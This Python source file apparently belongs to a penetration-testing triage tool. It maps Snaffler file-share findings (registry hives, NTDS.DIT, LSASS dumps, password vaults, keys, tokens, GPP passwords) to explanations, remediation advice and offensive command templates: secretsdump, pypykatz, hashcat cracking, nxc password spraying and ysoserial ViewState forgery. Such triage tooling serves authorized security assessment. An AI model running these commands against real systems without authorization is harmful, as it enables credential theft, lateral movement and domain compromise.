"""The built-in detectors.

Every default Snaffler rule whose MatchAction is Snaffle or CheckForKeys
(``snafflemap/data/snaffler_rules.json``) is named by exactly one built-in detector's
*rule_names*, or listed in :data:`UNCOVERED_RULES` with the reason it has none. Name,
extension and path signals are secondary: they let a specific detector replace a generic
one (``supersedes``) and make custom rules useful.

In action templates (:func:`snafflemap.analysis.actions.render_action`) ``{file}`` is
the local name of the downloaded file. Every hashcat mode cited was checked against
``hashcat -hh`` (hashcat 8.1.0); ``ppk2hashcat.py`` and ``mozilla2hashcat.py`` ship with
hashcat, the ``*2john`` converters with John the Ripper (jumbo).
"""

from __future__ import annotations

from collections.abc import Mapping
from types import MappingProxyType

from snafflemap.analysis.models import Detector

DETECTORS: tuple[Detector, ...] = (
    # --- Windows / Unix credential stores -----------------------------------
    Detector(
        id="windows-hives",
        label="Windows registry hive",
        category="hashes",
        why=(
            "SAM/SECURITY/SYSTEM hives hold local account NT hashes, LSA secrets "
            "(service account passwords) and cached domain logons."
        ),
        action=(
            "secretsdump.py -sam SAM -system SYSTEM -security SECURITY LOCAL"
            "  # fetch all three hives from the directory of {path}"
        ),
        remediation=(
            "Remove the hive copies, restrict the share, and rotate the local "
            "administrator (LAPS) and service account passwords."
        ),
        weight=30,
        usable=True,
        rule_names=("KeepWinHashesByName",),
    ),
    Detector(
        id="ntds-dit",
        label="Active Directory database (NTDS.DIT)",
        category="hashes",
        why="Every domain account's NT hash, krbtgt included: full domain compromise.",
        action=(
            "secretsdump.py -ntds {file} -system SYSTEM LOCAL"
            "  # SYSTEM hive of the same DC (Windows\\System32\\config\\SYSTEM)"
        ),
        remediation=(
            "Treat the domain as compromised: remove the copy, reset krbtgt twice "
            "and rotate all privileged passwords."
        ),
        weight=30,
        usable=True,
        filename_patterns=(r"^ntds\.dit$",),
        supersedes=("windows-hives",),
    ),
    Detector(
        id="unix-accounts",
        label="Unix account database",
        category="hashes",
        why=(
            "passwd and BSD pwd.db list local accounts; the hashes are normally "
            "in shadow (spwd.db on BSD), but an old passwd may still hold them."
        ),
        action=(
            "awk -F: '$2 ~ /^[$]/ {{print $1\":\"$2}}' {file}"
            "  # passwd: hashes only where field 2 is not 'x';"
            " pwd.db is a hash-free Berkeley DB: look for shadow / spwd.db nearby"
        ),
        remediation="Remove the copy and check whether shadow files sit alongside.",
        weight=15,
        rule_names=("KeepNixLocalHashesByName",),
    ),
    Detector(
        id="unix-hashes",
        label="Unix shadow file",
        category="hashes",
        why="shadow holds crypt(3) password hashes for local accounts.",
        action=(
            "awk -F: '$2 ~ /^[$]/ {{print $1\":\"$2}}' {file} > unix.hash"
            " && hashcat -m 1800 --username unix.hash wordlist.txt"
            "  # $6$ sha512crypt; $5$: -m 7400, $1$: -m 500, $2*$: -m 3200"
        ),
        remediation="Remove the copy and rotate the affected local passwords.",
        weight=25,
        crackable=True,
        filename_patterns=(r"^shadow$",),
        supersedes=("unix-accounts",),
    ),
    Detector(
        id="memory-dump",
        label="LSASS / full memory dump",
        category="memory",
        why=(
            "LSASS and full memory images hold logon credentials: NT hashes, "
            "Kerberos tickets and sometimes cleartext passwords."
        ),
        action=(
            "pypykatz lsa minidump {file}"
            "  # MEMORY.DMP: vol -f {file} windows.hashdump (SAM), windows.lsadump"
            " (LSA secrets), windows.cachedump, or pypykatz on the extracted"
            " lsass.exe; hiberfil.sys: convert to a raw image first"
        ),
        remediation=(
            "Delete the dump, find what produced it, and rotate every account "
            "logged on to that host."
        ),
        weight=30,
        usable=True,
        rule_names=("KeepMemDumpByName",),
    ),
    Detector(
        id="process-dump",
        label="Process memory dump",
        category="memory",
        why="A crash/process dump may contain credentials the process held in memory.",
        action=(
            "pypykatz lsa minidump {file}"
            "  # not LSASS: strings -el {file} | grep -iE 'pass|pwd|secret|token'"
        ),
        remediation="Delete stray dumps and restrict where crash dumps are written.",
        weight=20,
        rule_names=("KeepMemDumpByExtension",),
    ),
    # --- Password managers --------------------------------------------------
    Detector(
        id="password-vault",
        label="Password manager vault",
        category="credentials",
        why="An offline password-manager vault: crack the master password for every entry.",
        action=(
            "file {file}  # extract the hash with the vault's *2john helper,"
            " then john --wordlist=wordlist.txt vault.hash"
        ),
        remediation="Use a strong master password and keep vaults off file shares.",
        weight=22,
        crackable=True,
        rule_names=("KeepPassMgrsByExtension",),
    ),
    Detector(
        id="keepass",
        label="KeePass database",
        category="credentials",
        why="KeePass vault; crackable offline if the master password is weak.",
        action=(
            "keepass2john {file} > keepass.hash"
            " && hashcat -m 13400 --username keepass.hash wordlist.txt"
            "  # KDBX 4: -m 34300 (Argon2) or -m 34301 (AES-KDF)"
        ),
        remediation="Enforce a strong KeePass master password or key file.",
        weight=25,
        crackable=True,
        ext=(".kdbx", ".kdb"),
        supersedes=("password-vault",),
    ),
    Detector(
        id="password-safe",
        label="Password Safe v3 database",
        category="credentials",
        why="Password Safe vault; crackable offline.",
        action="hashcat -m 40011 {file} wordlist.txt  # hashcat reads the .psafe3 itself",
        remediation="Use a strong master password and keep vaults off file shares.",
        weight=25,
        crackable=True,
        ext=(".psafe3",),
        supersedes=("password-vault",),
    ),
    Detector(
        id="kwallet",
        label="KDE KWallet",
        category="credentials",
        why="KDE wallet; crackable offline.",
        action=(
            "kwallet2john.py {file} > kwallet.hash"
            " && john --wordlist=wordlist.txt kwallet.hash"
            "  # KWallet 4.13+ needs the wallet's .salt file from the same directory"
            " next to it; hashcat: -m 36400 (4.13+) or -m 36410 (older), --username"
        ),
        remediation="Use a strong wallet password and keep wallets off file shares.",
        weight=22,
        crackable=True,
        ext=(".kwallet",),
        supersedes=("password-vault",),
    ),
    Detector(
        id="apple-keychain",
        label="Apple keychain",
        category="credentials",
        why="macOS keychain; crackable offline.",
        action=(
            "keychain2john.py {file} > keychain.hash"
            " && hashcat -m 23100 --username keychain.hash wordlist.txt"
        ),
        remediation="Keep keychains off file shares.",
        weight=22,
        crackable=True,
        ext=(".keychain",),
        supersedes=("password-vault",),
    ),
    Detector(
        id="1password",
        label="1Password agile keychain",
        category="credentials",
        why="1Password vault; crackable offline.",
        action=(
            "1password2john.py {file} > 1password.hash"
            " && john --wordlist=wordlist.txt 1password.hash"
        ),
        remediation="Migrate off the legacy agile keychain and keep vaults off shares.",
        weight=22,
        crackable=True,
        ext=(".agilekeychain",),
        supersedes=("password-vault",),
    ),
    Detector(
        id="cyberark-credential",
        label="CyberArk credential / key file",
        category="credentials",
        why=(
            "CyberArk component credential files and vault keys authenticate PSM, "
            "CPM or replication users to the vault."
        ),
        action=(
            "strings -n 6 {file}"
            "  # names the vault user; Vault.ini nearby names the vault address"
        ),
        remediation=(
            "Restrict the CyberArk component directories, regenerate the credential "
            "files and rotate the vault users."
        ),
        weight=28,
        rule_names=("KeepCyberArkConfigsByName", "KeepCyberArkByExtension"),
        ext=(".cred", ".pass"),
        supersedes=("password-vault",),
    ),
    # --- Keys and certificates ----------------------------------------------
    Detector(
        id="private-key",
        label="Private key",
        category="key",
        why="Private key material: SSH, TLS or code-signing access as its owner.",
        action=(
            "ssh-keygen -y -f {file}"
            "  # prints the public key when unencrypted; find where it is authorized"
        ),
        remediation="Rotate the key pair and revoke the exposed key.",
        weight=28,
        rule_names=("KeepSSHKeysByFileName", "KeepInlinePrivateKey"),
        filename_patterns=(r"^id_(rsa|dsa|ecdsa|ed25519)$",),
        context_patterns=(r"-----BEGIN [A-Z ]*PRIVATE KEY", r"PuTTY-User-Key-File-"),
        analyzer="private-key",
        supersedes=("certificate", "ssh-directory", "code-secret"),
    ),
    Detector(
        id="putty-key",
        label="PuTTY private key",
        category="key",
        why="PuTTY private key: SSH access as its owner, after cracking if encrypted.",
        action=(
            "ppk2hashcat.py {file} > ppk.hash && hashcat -m 37800 ppk.hash wordlist.txt"
            "  # PPK v3 (Argon2): -m 37801; unencrypted: puttygen {file} -O private-openssh"
        ),
        remediation="Rotate the key pair and revoke the exposed key.",
        weight=28,
        rule_names=("KeepSSHKeysByFileExtension",),
        ext=(".ppk",),
        analyzer="private-key",
        supersedes=("ssh-directory",),
    ),
    Detector(
        id="ssh-directory",
        label="File in a .ssh directory",
        category="key",
        why=(
            "authorized_keys, config and known_hosts map which accounts and hosts "
            "trust each other; private keys often sit alongside."
        ),
        action="cat {file}  # look for id_* private keys in the same directory",
        remediation="Remove .ssh directories from file shares and rotate any keys there.",
        weight=18,
        rule_names=("KeepSSHFilesByPath",),
    ),
    Detector(
        id="certificate",
        label="Certificate file",
        category="certificate",
        why=(
            "Certificate container; with a private key it can authenticate "
            "(PKINIT/Schannel) or sign as its subject."
        ),
        action="openssl storeutl -noout -text {file}",
        remediation=(
            "Remove the file, revoke the certificate and protect exported keys "
            "with a strong password."
        ),
        weight=15,
        rule_names=("RelayCertByExtension",),
        ext=(".pem", ".der", ".pfx", ".pk12", ".p12", ".pkcs12"),
        analyzer="x509",
    ),
    # --- Cloud and source control -------------------------------------------
    Detector(
        id="cloud-api-credentials",
        label="Cloud CLI credentials",
        category="cloud",
        why="Cloud CLI configuration with long-lived API credentials.",
        action="cat {file}  # the access key or token in it authenticates the cloud CLI",
        remediation="Revoke the keys, use short-lived credentials, keep CLI config off shares.",
        weight=26,
        rule_names=("KeepCloudApiKeysByPath", "KeepCloudApiKeysByName"),
    ),
    Detector(
        id="aws-credentials",
        label="AWS CLI credentials",
        category="cloud",
        why="Long-term AWS access keys for one or more profiles.",
        action=(
            "AWS_SHARED_CREDENTIALS_FILE={file} aws sts get-caller-identity"
            "  # one call per [profile]: --profile NAME"
        ),
        remediation="Deactivate the access keys and move to SSO / short-lived credentials.",
        weight=28,
        path_patterns=(r"\\\.aws\\(credentials|config)$",),
        supersedes=("cloud-api-credentials",),
    ),
    Detector(
        id="digitalocean-token",
        label="DigitalOcean API token",
        category="cloud",
        why="doctl / tugboat configuration with a DigitalOcean API token.",
        action="doctl --config {file} account get  # .tugboat: the access_token line",
        remediation="Revoke the token in the DigitalOcean control panel.",
        weight=26,
        filename_patterns=(r"^\.tugboat$",),
        path_patterns=(r"doctl\\config\.yaml$",),
        supersedes=("cloud-api-credentials",),
    ),
    Detector(
        id="aws-keys-in-code",
        label="AWS key in code",
        category="cloud",
        why="An AWS access key id, often with its secret, hard-coded in a file.",
        action=(
            'AWS_ACCESS_KEY_ID="${{KEY_ID:?}}" AWS_SECRET_ACCESS_KEY={secret}'
            " aws sts get-caller-identity  # KEY_ID: the AKIA/ASIA id in the file"
        ),
        remediation="Deactivate the key and load credentials from a secret store.",
        weight=24,
        rule_names=("KeepAwsKeysInCode",),
        secret_types=("aws-secret-key",),
    ),
    Detector(
        id="git-credentials",
        label="git stored credentials",
        category="source-control",
        why="git's credential store keeps https usernames and tokens in plaintext.",
        action=(
            "cat {file}"
            "  # each line is https://USER:TOKEN@HOST; check a token against the"
            " host's API, e.g. curl -fsu USER:TOKEN https://api.github.com/user;"
            " git ls-remote needs a repository path after the host"
        ),
        remediation="Revoke the tokens and use a credential manager instead of the store.",
        weight=26,
        usable=True,
        rule_names=("KeepGitCredsByName",),
        filename_patterns=(r"^\.git-credentials$",),
    ),
    Detector(
        id="slack-token",
        label="Slack token / webhook",
        category="cloud",
        why="Slack API tokens read workspace messages and files; webhooks post messages.",
        action=(
            'curl -s -H "Authorization: Bearer "{secret} https://slack.com/api/auth.test'
            "  # a hooks.slack.com URL can only post messages"
        ),
        remediation="Revoke the token in the Slack app settings.",
        weight=20,
        rule_names=("KeepSlackTokensInCode",),
        secret_types=("slack-token",),
    ),
    # --- Shares, remote access and network ----------------------------------
    Detector(
        id="admin-share",
        label="Readable admin share",
        category="admin-access",
        why="C$ / ADMIN$ readable usually means local administrator on the host.",
        action=(
            'secretsdump.py "${{SNAFFLER_DOMAIN:?}}/${{SNAFFLER_USER:?}}@"{host}'
            "  # remote SAM/LSA dump as the account Snaffler ran as (set both)"
        ),
        remediation="Remove the account from the host's local Administrators group.",
        weight=30,
        usable=True,
        rule_names=("KeepDollarShares",),
    ),
    Detector(
        id="sccm-contentlib",
        label="SCCM content library share",
        category="deployment",
        why="Readable SCCMContentLib$: packages and scripts often embed credentials.",
        action=(
            'cmloot.py "${{SNAFFLER_DOMAIN:?}}/${{SNAFFLER_USER:?}}@"{host}'
            " -cmlootinventory sccmfiles.txt"
            "  # then -cmlootdownload sccmfiles.txt"
        ),
        remediation="Restrict SCCMContentLib$ and remove credentials from packages.",
        weight=15,
        rule_names=("KeepSCCMShares",),
    ),
    Detector(
        id="remote-access-config",
        label="Remote-access client config",
        category="remote-access",
        why="Saved remote-access sessions: hosts, users and (encrypted) passwords.",
        action=(
            "grep -niE 'pass|user|host' {file}"
            "  # MobaXterm: decrypt saved passwords with MobaXterm-Cipher"
        ),
        remediation="Remove saved credentials from remote-access client configs.",
        weight=22,
        rule_names=("KeepRemoteAccessConfByName", "KeepRemoteAccessConfByExtension"),
    ),
    Detector(
        id="mremoteng",
        label="mRemoteNG connections (confCons.xml)",
        category="remote-access",
        why=(
            "mRemoteNG saves connection passwords encrypted with a master password "
            "that defaults to 'mR3m'."
        ),
        action="mremoteng_decrypt.py -rf {file}  # custom master password: -p PASSWORD",
        remediation="Set a strong mRemoteNG master password and rotate the saved passwords.",
        weight=28,
        filename_patterns=(r"^confCons\.xml$",),
        supersedes=("remote-access-config",),
    ),
    Detector(
        id="rdcman",
        label="RDCMan connection file (.rdg)",
        category="remote-access",
        why="Remote Desktop Connection Manager saves passwords as DPAPI blobs of the file's owner.",
        action=(
            "grep -n '<password>' {file}"
            "  # decrypt the blobs with the owner's DPAPI masterkey (SharpDPAPI rdg)"
        ),
        remediation="Remove saved passwords from .rdg files and rotate them.",
        weight=22,
        ext=(".rdg",),
        supersedes=("remote-access-config",),
    ),
    Detector(
        id="openvpn-config",
        label="OpenVPN profile",
        category="remote-access",
        why="An .ovpn profile with an inline key or auth file gives VPN access.",
        action=(
            "grep -nE 'auth-user-pass|<key>|PRIVATE KEY' {file}"
            "  # inline key: openvpn --config {file}"
        ),
        remediation="Revoke the client certificate and remove profiles from shares.",
        weight=18,
        ext=(".ovpn",),
        supersedes=("remote-access-config",),
    ),
    Detector(
        id="rdp-file",
        label="RDP file with saved password",
        category="remote-access",
        why="'password 51:b:' is a DPAPI blob of the user who saved the connection.",
        action=(
            "grep -n 'password 51:b:' {file}"
            "  # decrypt the hex blob with that user's DPAPI masterkey (dpapi.py unprotect)"
        ),
        remediation="Do not save RDP passwords in .rdp files; rotate the password.",
        weight=15,
        rule_names=("KeepRdpPasswords",),
    ),
    Detector(
        id="network-device-config",
        label="Network device configuration",
        category="network",
        why=(
            "Router/switch configs hold enable secrets, local users, SNMP "
            "communities and VPN keys."
        ),
        action=(
            "grep -nE '(password|secret|key) [0-9]|community|pre-shared' {file}"
            "  # type 7 is decoded by SnaffleMap; type 5: hashcat -m 500,"
            " type 8: -m 40021, type 9: -m 9300"
        ),
        remediation="Remove config backups from shares; use type 8/9 secrets and rotate them.",
        weight=25,
        rule_names=("KeepNetConfigFileByName", "KeepNetConfigCreds"),
    ),
    # --- Services, applications and deployment ------------------------------
    Detector(
        id="kerberos-ccache",
        label="Kerberos ticket cache",
        category="kerberos",
        why="A credential cache holds Kerberos tickets usable until they expire.",
        action=(
            "KRB5CCNAME={file} klist"
            '  # still valid: KRB5CCNAME={file} nxc smb "${{DC:?}}" --use-kcache'
        ),
        remediation="Remove ticket caches from shares and purge the user's tickets.",
        weight=20,
        rule_names=(
            "KeepKerberosCredentialsByExtension",
            "KeepKerberosCredentialsByName",
        ),
    ),
    Detector(
        id="kerberos-keytab",
        label="Kerberos keytab",
        category="kerberos",
        why="A keytab holds a principal's long-term keys: authenticate as it indefinitely.",
        action="keytabextract.py {file}  # NT hash / AES keys for pass-the-key",
        remediation="Remove the keytab and rotate the principal's password.",
        weight=26,
        usable=True,
        ext=(".keytab",),
        supersedes=("kerberos-ccache",),
    ),
    Detector(
        id="jenkins-credentials",
        label="Jenkins credentials",
        category="credentials",
        why=(
            "Jenkins credential stores decrypt offline with master.key and "
            "hudson.util.Secret from the same JENKINS_HOME."
        ),
        action=(
            "jenkins-credentials-decryptor -m master.key -s hudson.util.Secret -c {file}"
            "  # fetch secrets/master.key and secrets/hudson.util.Secret too"
        ),
        remediation="Restrict JENKINS_HOME and rotate every stored credential.",
        weight=26,
        rule_names=("KeepJenkinsByName",),
    ),
    Detector(
        id="firefox-logins",
        label="Firefox saved logins",
        category="browser",
        why="logins.json passwords decrypt with key4.db from the same profile.",
        action=(
            'firefox_decrypt.py "${{PROFILE_DIR:?}}"'
            "  # the profile holding {file} and key4.db; primary password set:"
            " mozilla2hashcat.py key4.db > ff.hash && hashcat -m 26100 ff.hash wordlist.txt"
        ),
        remediation="Remove roaming browser profiles from shares; rotate the saved passwords.",
        weight=22,
        rule_names=("KeepFFRegexRed",),
    ),
    Detector(
        id="viewstate-machinekey",
        label="ASP.NET machineKey",
        category="config",
        why="A static validationKey lets you forge ViewState: remote code execution.",
        action=(
            "ysoserial.exe -p ViewState -g TypeConfuseDelegate -c 'cmd /c whoami'"
            ' --path="/default.aspx" --apppath="/" --validationalg="${{ALG:?}}"'
            " --validationkey={secret}"
            "  # ALG: the machineKey's validation= value (SHA1 when absent);"
            " add --decryptionkey/--decryptionalg if set"
        ),
        remediation="Rotate the machineKey and stop sharing it between applications.",
        weight=28,
        rule_names=("KeepCSharpViewstateKeys",),
        # The rule matches any quoted validationKey, AutoGenerate included.
        context_patterns=(r"validationKey\s*=\s*[\"'][0-9A-F]{40,}",),
        require_context=True,
        secret_types=("aspnet-validation-key",),
    ),
    Detector(
        id="db-connection-string",
        label="Database credentials",
        category="database",
        why="A database connection string or connect call with an inline password.",
        action=(
            'nxc mssql "${{DB_HOST:?}}" -u "${{DB_USER:?}}" -p={secret} --local-auth'
            "  # host and user from the same connection string; other engines: mysql/psql"
        ),
        remediation="Move the credential to a secret store and rotate it.",
        weight=22,
        rule_names=(
            "KeepCSharpDbConnStringsRed",
            "KeepDbConnStringPw",
            "KeepJavaDbConnStrings",
            "KeepPerlDbConnStrings",
            "KeepPhpDbConnStrings",
            "KeepPyDbConnStrings",
            "KeepRubyDbConnStrings",
        ),
        secret_types=("connection-string-password", "db-password", "url-credentials"),
    ),
    Detector(
        id="sql-account",
        label="SQL login creation script",
        category="database",
        why="A script that creates or alters a database login with its password.",
        action=(
            'nxc mssql "${{DB_HOST:?}}" -u "${{DB_USER:?}}" -p={secret} --local-auth'
            "  # the login the script creates"
        ),
        remediation="Remove passwords from deployment scripts and rotate the login.",
        weight=20,
        rule_names=("KeepSqlAccountCreation",),
        secret_types=("sql-password",),
    ),
    Detector(
        id="code-secret",
        label="Hard-coded password or key",
        category="credentials",
        why="A password or API key assigned in code or configuration.",
        action=(
            'nxc smb "${{TARGETS:?}}" -u "${{USERS:?}}" -p={secret} --continue-on-success'
            "  # check the lockout policy first; also try the service the file configures"
        ),
        remediation="Move the secret to a secret store and rotate it.",
        weight=18,
        rule_names=("KeepPassOrKeyInCode",),
    ),
    Detector(
        id="gpp-cpassword",
        label="GPP cpassword",
        category="credentials",
        why="Group Policy Preferences password in SYSVOL; the AES key is public (MS14-025).",
        action="gpp-decrypt {secret}",
        remediation="Remove cpassword from SYSVOL GPP files, rotate the account, apply MS14-025.",
        weight=30,
        filename_patterns=(
            r"^(Groups|Services|ScheduledTasks|DataSources|Printers|Drives)\.xml$",
        ),
        # An empty cpassword="" (Drives.xml, users without a password) does not count.
        context_patterns=(r"\bcpassword\s*=\s*\"[^\"]",),
        require_context=True,
        secret_types=("gpp-cpassword",),
        supersedes=("code-secret",),
    ),
    Detector(
        id="cmd-credentials",
        label="Credentials on a command line",
        category="credentials",
        why="net use / net user / psexec / schtasks / cmdkey invoked with a password.",
        action=(
            'nxc smb "${{TARGET:?}}" -u {user} -p={secret}'
            "  # target from the same command line"
        ),
        remediation="Remove passwords from scripts and rotate the account.",
        weight=20,
        rule_names=("KeepCmdCredentials",),
        secret_types=(
            "net-use-password",
            "net-user-password",
            "cmdkey-password",
            "psexec-password",
            "runas-password",
            "schtasks-password",
        ),
    ),
    Detector(
        id="powershell-credential",
        label="PowerShell credential",
        category="credentials",
        why="ConvertTo-SecureString -AsPlainText / NetworkCredential with an inline password.",
        action=(
            'nxc smb "${{TARGET:?}}" -u {user} -p={secret}'
            "  # the account the script builds the credential for"
        ),
        remediation="Use a vault or gMSA instead of inline passwords; rotate the account.",
        weight=20,
        rule_names=("KeepPsCredentials",),
        secret_types=("powershell-plaintext",),
    ),
    Detector(
        id="unattend",
        label="Unattend / sysprep answer file",
        category="credentials",
        why="Answer files embed the local administrator or auto-logon password.",
        action=(
            'nxc smb "${{TARGETS:?}}" -u {user} -p={secret} --local-auth'
            "  # an image's local admin password is often the same on every host;"
            " a DOMAIN\\user (AutoLogon) account: -u user -d DOMAIN, no --local-auth"
        ),
        remediation="Strip credentials from answer files and use LAPS.",
        weight=26,
        rule_names=("KeepUnattendXmlRegexRed",),
        filename_patterns=(r"^(auto)?unattend\.xml$", r"^sysprep\.(xml|inf)$"),
        context_patterns=(r"<(AdministratorPassword|Password)>",),
        require_context=True,
        secret_types=("unattend-password",),
    ),
    Detector(
        id="mdt-customsettings",
        label="MDT CustomSettings.ini",
        category="deployment",
        why="MDT rules often hold the domain-join and deployment account passwords.",
        action=(
            "grep -inE '^(DomainAdmin|DomainAdminPassword|DomainAdminDomain|UserID"
            "|UserPassword|UserDomain|AdminPassword)=' {file}"
            "  # also fetch Bootstrap.ini from the same Control directory"
        ),
        remediation="Remove passwords from MDT rules and rotate the deployment accounts.",
        weight=24,
        rule_names=("KeepDomainJoinCredsByName", "KeepDomainJoinCredsByPath"),
    ),
    Detector(
        id="sccm-pxe-vars",
        label="SCCM PXE / task-sequence variables",
        category="deployment",
        why=(
            "PXE media variable files and task-sequence policy decrypt to the "
            "network access account and task-sequence credentials."
        ),
        action=(
            "pxethief.py 5 {file}"
            "  # prints the media-password hash; then pxethief.py 3 {file} PASSWORD"
        ),
        remediation="Set a strong PXE password, remove the NAA, and rotate the accounts.",
        weight=26,
        crackable=True,
        rule_names=("KeepSCCMBootVarCredsByPath",),
    ),
    Detector(
        id="vm-disk",
        label="Virtual machine disk",
        category="backup",
        why="A VM disk holds the guest's SAM/SYSTEM hives (or NTDS.DIT on a DC).",
        action=(
            "guestmount -a {file} -i --ro /mnt/vm"
            "  # then secretsdump.py -sam .../config/SAM -system .../config/SYSTEM LOCAL"
        ),
        remediation="Restrict VM storage and rotate the guest's local accounts.",
        weight=22,
        rule_names=("KeepVMDisksByExtension",),
    ),
    Detector(
        id="deploy-image",
        label="Deployment image",
        category="backup",
        why="WIM/OVA images contain the build's registry hives and baked-in secrets.",
        action=(
            "wimlib-imagex extract {file} 1 /Windows/System32/config --dest-dir=hives"
            "  # .ova/.ovf: tar -xf the appliance and mount its disks"
        ),
        remediation="Restrict image shares and remove credentials from images.",
        weight=15,
        rule_names=("KeepDeployImageByExtension",),
    ),
    Detector(
        id="database-file",
        label="Database file or backup",
        category="database",
        why="Database files and backups attach offline: their data and SQL login hashes.",
        action=(
            "file {file}  # attach/restore it on a local SQL Server, then"
            " SELECT name, password_hash FROM sys.sql_logins (hashcat -m 1731)"
        ),
        remediation="Restrict database backup shares and encrypt backups.",
        weight=12,
        rule_names=("KeepDatabaseByExtension",),
    ),
    Detector(
        id="pcap",
        label="Packet capture",
        category="network",
        why="Captures may contain cleartext protocol credentials and NetNTLM exchanges.",
        action="Pcredz -f {file}  # NetNTLMv2: hashcat -m 5600",
        remediation="Delete captures from shares.",
        weight=12,
        rule_names=("KeepPcapByExtension",),
    ),
    Detector(
        id="db-client-config",
        label="Database client configuration",
        category="database",
        why="Database tools save connections and passwords (.pgpass, DBeaver, SSMS ...).",
        action="grep -niE 'pass|pwd' {file}  # .pgpass lines: host:port:db:user:password",
        remediation="Remove saved database passwords and rotate them.",
        weight=22,
        rule_names=("KeepDbMgtConfigByName",),
    ),
    Detector(
        id="pgpass",
        label="PostgreSQL password file",
        category="database",
        why="A .pgpass file stores PostgreSQL passwords in plaintext.",
        action=(
            'chmod 600 {file} && PGPASSFILE={file} psql -w -h "${{PG_HOST:?}}"'
            ' -U "${{PG_USER:?}}" -d "${{PG_DB:?}}"'
            "  # each line is host:port:database:user:password"
        ),
        remediation="Remove the file from the share and rotate the passwords.",
        weight=24,
        usable=True,
        filename_patterns=(r"^\.pgpass$", r"^pgpass\.conf$"),
        supersedes=("db-client-config",),
    ),
    Detector(
        id="dbeaver-credentials",
        label="DBeaver saved credentials",
        category="database",
        why="DBeaver encrypts saved credentials with a fixed, public AES key.",
        action=(
            "openssl aes-128-cbc -d -K babb4a9f774ab853c96c2d653dfe544a"
            " -iv 00000000000000000000000000000000 -in {file} | dd bs=1 skip=16"
        ),
        remediation="Do not save DBeaver passwords on shared storage; rotate them.",
        weight=24,
        filename_patterns=(r"^credentials-config\.json$",),
        supersedes=("db-client-config",),
    ),
    Detector(
        id="ftp-config",
        label="FTP client/server configuration",
        category="credentials",
        why="FileZilla and other FTP tools store passwords in plaintext or base64.",
        action="grep -niE 'pass|user|host' {file}  # FileZilla base64 is decoded by SnaffleMap",
        remediation="Remove saved FTP passwords and rotate them.",
        weight=22,
        rule_names=("KeepFtpClientConfigConfigByName", "KeepFtpServerConfigByName"),
    ),
    Detector(
        id="credential-config",
        label="Credential configuration file",
        category="credentials",
        why="A file Snaffler knows by name to store credentials.",
        action="grep -niE 'pass|user|secret|token' {file}",
        remediation="Remove the file from the share and rotate what it holds.",
        weight=18,
        rule_names=("KeepConfigByName",),
    ),
    Detector(
        id="htpasswd",
        label="Apache .htpasswd",
        category="hashes",
        why="Web basic-auth users with crypt/apr1/bcrypt password hashes.",
        action=(
            "hashcat -m 1600 --username {file} wordlist.txt"
            "  # $apr1$; $2y$ bcrypt: -m 3200; {{SHA}}: -m 101"
        ),
        remediation="Remove the file from the share and rotate the passwords.",
        weight=22,
        crackable=True,
        filename_patterns=(r"^\.htpasswd$",),
        supersedes=("credential-config",),
    ),
    Detector(
        id="php-config",
        label="MediaWiki LocalSettings.php",
        category="config",
        why="Holds the wiki's database password and secret keys.",
        action="grep -nE '[$]wg(DBuser|DBpassword|SecretKey|UpgradeKey)' {file}",
        remediation="Restrict the web root and rotate the database password.",
        weight=20,
        rule_names=("KeepPhpByName",),
    ),
    Detector(
        id="ruby-config",
        label="Ruby / Chef configuration",
        category="config",
        why="Rails database.yml and secret tokens, Chef knife.rb keys, OAuth provider secrets.",
        action="grep -niE 'password|secret|key' {file}",
        remediation="Move the secrets to a secret store and rotate them.",
        weight=20,
        rule_names=("KeepRubyByName",),
    ),
    Detector(
        id="infra-as-code",
        label="Infrastructure configuration",
        category="config",
        why=(
            "Terraform variables, Azure service configs and F5 UCS backups "
            "(which include password hashes and the master key)."
        ),
        action=(
            "tar -tzf {file}"
            "  # .ucs (F5): extract config/bigip.conf and etc/shadow;"
            " .tfvars/.cscfg: read the variable values"
        ),
        remediation="Keep IaC secrets in a vault and restrict backup shares.",
        weight=22,
        rule_names=("KeepInfraAsCodeByExtension",),
    ),
    Detector(
        id="password-file",
        label="Password list document",
        category="credentials",
        why="A document named for passwords or accounts.",
        action=(
            "office2john.py {file} > office.hash"
            " && hashcat -m 9600 --username office.hash wordlist.txt"
            "  # only if the Office document is encrypted (Office 2013); else just read it"
        ),
        remediation="Move the passwords to a password manager and rotate them.",
        weight=24,
        rule_names=("KeepPasswordFilesByName",),
    ),
    Detector(
        id="shell-history",
        label="Shell history",
        category="credentials",
        why="Command history often holds passwords typed on the command line.",
        action="grep -niE 'pass|pwd|secret|token|-p ' {file}",
        remediation="Clear the history and rotate any credential found in it.",
        weight=12,
        rule_names=("KeepShellHistoryByName",),
    ),
    Detector(
        id="shell-rc",
        label="Shell / tool dotfile",
        category="config",
        why="Dotfiles (.env, .npmrc, .bashrc ...) often export tokens and passwords.",
        action="grep -niE 'pass|secret|token|key|auth' {file}",
        remediation="Remove secrets from dotfiles and rotate them.",
        weight=10,
        rule_names=("KeepShellRcFilesByName",),
    ),
    Detector(
        id="netrc",
        label=".netrc credentials",
        category="credentials",
        why="netrc stores machine/login/password triples in plaintext.",
        action="cat {file}  # machine HOST login USER password PASS",
        remediation="Remove the file and rotate the passwords.",
        weight=22,
        usable=True,
        filename_patterns=(r"^[._]netrc$",),
        supersedes=("shell-rc",),
    ),
)

#: Default Snaffle/CheckForKeys rules no built-in detector covers, and why.
#: Their findings still get the triage points and floor, and any extracted
#: credentials.
UNCOVERED_RULES: Mapping[str, str] = MappingProxyType(
    {
        "KeepNameContainsGreen": (
            "a name-only hint (passw, secret, credential ...): there is nothing "
            "to do beyond reading the file"
        ),
        "KeepCSharpDbConnStringsYellow": (
            "an Integrated Security connection string carries no credential"
        ),
        "KeepS3UriPrefixInCode": "an S3 bucket URI is a lead, not a credential",
        "KeepDefenderConfigByName": (
            "Defender configuration informs evasion; it grants no access"
        ),
    }
)
